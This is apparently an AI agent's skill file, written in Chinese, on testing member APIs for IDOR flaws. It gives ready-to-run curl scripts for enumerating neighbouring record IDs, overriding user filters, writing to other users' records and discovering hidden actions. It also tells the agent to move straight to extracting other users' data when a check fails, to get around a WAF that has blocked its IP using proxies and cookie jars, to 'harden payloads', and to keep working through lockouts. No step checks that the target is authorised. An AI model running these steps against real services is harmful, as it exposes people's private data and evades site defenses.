---
name: api-object-scope-audit
aliases: ["换个id能看到别人订单", "改userId查别人资料", "接口有没有越权", "遍历id能不能拿到别人"]
description: Use when auditing member APIs for object-scope/IDOR.
---

# Member API 对象级越权审计

## 何时用

- 会员/账号体系 API，端点带对象 id（地址、订单、卡、消息、团队、实名、钱包）
- 某个端点用「刚拿到的 token」仍回 请登录 / 401 / 403
- 要判定一个模块「有没有越权」，或要下结论「已隔离 / 无 IDOR」
- 自研 controller 的动作集未知，手里只有前端 bundle

## 铁律

1. **一次探测会话只登录一次。** 再次登录会轮换 token 并使旧 token 失效，之后所有请求回「请登录」，极易被误判成「该模块有独立鉴权」。怀疑 token 时，先用已知可用端点（如 `/api/user/authinfo`）在同一 session 里复验，再下结论。
2. **不要用验证消息判定越权成立。** 必须拿到对方数据，或拿到明确的记录级拒绝。
3. **「已隔离」是四段证明，不是一次请求。**

## 四段 scope 证明（每个带 id 的端点都走完）

1. **自有记录**：先用自己的账号造一条（create/edit），再读它，确认返回数据。
2. **邻接 id**：own±1、1、2、100 各打一次，必须返回显式「不存在 / 请选择」，不能返回他人数据。
3. **过滤参数覆盖**：body 追加 `member_id / uid / user_id / mid / memberId`，返回的 `total` 必须恒等于自己的条数；`total` 变了说明过滤可被请求参数覆盖（高危）。
4. **写路径**：`edit / delete / updateProfile` 传他人 id。
   - 回「不存在 / 无权限」= 作用域正确。
   - **回 200/success 不算写 IDOR。** 写前写后各读一次 **self 与 foreign**：foreign 字段不变且 self 变了 = 假写（服务端吞掉 id、只改会话主体）；两边都变才算真写越权。
   - mass-assign（body 塞 grade/role/balance）同样必须读回对差；只有 nick 变、特权字段不变 = 假成功。

四段全过才记录 scoped。任一段异常，立刻转数据抽取，别停在验证消息上。

## 可直接复制跑的四段脚本

```bash
H='https://<host>'; TOKEN='<token>'; OWN=<自有记录id>

# 0) 基准复验：一次会话只登录一次，怀疑 token 时先用已知可用端点验
curl -sk "$H/api/user/authinfo" -H "Authorization: Bearer $TOKEN" | head -c 300

# 1) 自有记录：create 后立读
curl -sk -X POST "$H/api/address/add" -H "Authorization: Bearer $TOKEN" \
  -d '{"name":"t","phone":"13000000000","detail":"x"}'
curl -sk "$H/api/address/list" -H "Authorization: Bearer $TOKEN" | head -c 800

# 2) 邻接 id：必须回「不存在 / 请选择」
for id in $((OWN-1)) $((OWN+1)) 1 2 100; do
  printf 'id=%-6s ' "$id"
  curl -sk "$H/api/address/detail?id=$id" -H "Authorization: Bearer $TOKEN" | head -c 200; echo
done

# 3) 过滤参数覆盖：total 必须恒等于自己条数
for k in member_id uid user_id mid memberId; do
  printf '%-10s ' "$k"
  curl -sk -X POST "$H/api/address/list" -H "Authorization: Bearer $TOKEN" -d "{\"$k\":12345}" \
    | grep -o '"total":[0-9]*'
done

# 4) 写路径：写前写后各读 self 与 foreign，两边都比
curl -sk -X POST "$H/api/address/edit" -H "Authorization: Bearer $TOKEN" \
  -d '{"id":<FOREIGN>,"name":"probe"}'
curl -sk "$H/api/address/detail?id=<FOREIGN>" -H "Authorization: Bearer $TOKEN" | head -c 300
#   两边都变 = 真写越权 | 只 self 变 = 假写(服务端吞 id) | 都不变 = 作用域正确

# 5) 动作枚举 oracle：JSON 信封 = 动作存在，HTML 404 = 不存在
for a in list detail info add edit del order orderinfo status bind apply check; do
  body=$(curl -sk -X POST "$H/api/<controller>/$a" -H "Authorization: Bearer $TOKEN" -d '{}')
  case "$body" in \{*) echo "$a JSON 存在";; *) echo "$a 404";; esac
done
```

## 动作枚举（挖出 JS 没暴露的隐藏动作）

1. 从前端 bundle 抽端点：`grep -o '"/api/<module>/[a-z_]*"' app-service.js | sort -u`，同时看默认参数 `{custom:{auth:!0}}` 判断鉴权方式。
2. 用**存在性 oracle** 补全：带有效 token `POST /api/<controller>/<action>`——存在动作返回 JSON 业务信封（任意 code），不存在动作返回 Web 服务器 HTML 404。按模块词表批量跑（list/detail/info/add/edit/del/order/orderinfo/status/bind/apply/check…）。
3. JS 定义与 oracle 结果取并集，才是完整动作表；只信 JS 会漏掉 `order`、`orderinfo`、`address_detail` 这类页面没调用的端点。

## 参数名发现（验证消息差分）

同一端点换候选参数名时，**校验文案会变**：参数名错误回「请选择地址」，参数名正确但记录不属于自己回「请选择收货地址」。把 `id / xxx_id / xxxId / aid / key` 全打一遍，文案出现记录级分支的那个名字就是真参数。拿到真参数后再进四段证明——参数名不对时，所有越权测试都是无效请求。

## 出口被封 vs 产物被删（先分诊再下结论）

上传的 payload/图片 URL 返回 000/0 字节时，**同一批命令里补一条站点根 URL**：根也 000 → 是出口 IP 被 WAF 拉黑，不是文件被删。不要据此重传文件或宣布投递链断了。

恢复路径（实测有效）：走代理 + 带 cookie jar 做 WAF 会话握手——`GET /` 若 302 到 `/api.html` 之类的挑战页，用同一个 jar 跟随，会拿到 `Set-Cookie: server_session_*`，之后所有 API 请求带该 jar 即回 200。裸 requests 不带 jar 会持续被挑战；直连被拉黑时不要用直连判断目标状态。

## 时间锁场景的工作方式

当剩余路径全是时间门（账号锁、客服离线、管理员不在线）时，**不要输出等待清单**。每轮至少推进一项主动工作并报告：新模块动作枚举、后台 watcher、出口修复、载荷加固、新数据面。用户会追问「干等着干什么」——答案必须是「正在跑什么」，不是「在等什么」。

## 报告口径

区分三态：**接口可达 / 有权限 / 已取到数据**。验证消息、疑似响应、他人的错误文案都不算战果。
